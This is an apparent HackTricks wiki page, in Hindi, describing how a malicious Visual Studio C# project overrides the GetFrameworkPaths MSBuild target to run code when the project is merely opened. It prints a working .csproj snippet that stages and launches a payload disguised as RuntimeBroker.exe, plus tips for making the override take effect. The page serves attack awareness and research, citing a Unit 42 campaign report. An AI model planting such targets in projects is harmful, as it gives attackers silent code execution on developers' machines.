# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Visual Studio प्रोजेक्ट डिज़ाइन-टाइम MSBuild निष्पादन

{{#include ../banners/hacktricks-training.md}}

Visual Studio में C# प्रोजेक्ट खोलना निष्क्रिय रूप से पढ़ना नहीं है। इसका डिज़ाइन-टाइम बिल्ड, डेवलपर द्वारा Build या Run चुनने से **पहले**, IntelliSense, references और debugging को initialize करने के लिए नामित MSBuild targets को invoke करता है। `GetFrameworkPaths` उन targets में से एक है। इसे फिर से परिभाषित करने वाला प्रोजेक्ट, अलग से payload पर क्लिक किए बिना, प्रोजेक्ट लोड को user-context code execution में बदल सकता है।<sup>[[1]](#references)[[2]](#references)</sup>

रिपोर्ट किए गए प्रोजेक्ट ने resource files घोषित कीं, फिर साथ में रखे गए payload को स्टेज करने और लॉन्च करने के लिए अपने replacement target में `MakeDir`, `Copy` और `Exec` का उपयोग किया। यह संक्षिप्त अंश स्रोत के Figure 6 में दिखाए गए execution path को सुरक्षित रखता है; इसे `.csproj` के अंदर होना चाहिए, standalone XML फ़ाइल में नहीं।<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**इम्पोर्ट का क्रम महत्वपूर्ण है:** MSBuild किसी target की *आखिरी* परिभाषा का उपयोग करता है। किसी project file में लिखा गया target, Microsoft target को बदल देगा, इसकी गारंटी नहीं है—अगर बाद में कोई इम्पोर्ट उसे फिर से परिभाषित करता है। `<Project Sdk="...">` का उपयोग करने वाले SDK-शैली के projects, project body के बाद SDK targets को अंतर्निहित रूप से इम्पोर्ट करते हैं, इसलिए यह मानने के बजाय कि यह सटीक override हर project में काम करता है, मूल्यांकित इम्पोर्ट क्रम की जाँच करें। `MSBuild.exe -preprocess:expanded.xml project.csproj` project को build किए बिना इम्पोर्ट का विस्तार करता है और प्रभावी target परिभाषा का पता लगाने में मदद कर सकता है।<sup>[[3]](#references)[[4]](#references)</sup>

यह developer-project execution surface है, VSIX extension installation नहीं, और अपने आप में privilege escalation भी नहीं है। यदि staged executable किसी malicious पास के `.exe.config` या DLL का उपयोग करता है, तो [AppDomainManager hijacking और DLL sideloading](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/) देखें।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Unit 42 - Blinder Tunnel अभियान ने इराकी बुनियादी ढाँचे को निशाना बनाया](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Visual Studio एकीकरण (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - MSBuild Targets](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - MSBuild कमांड-लाइन संदर्भ](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
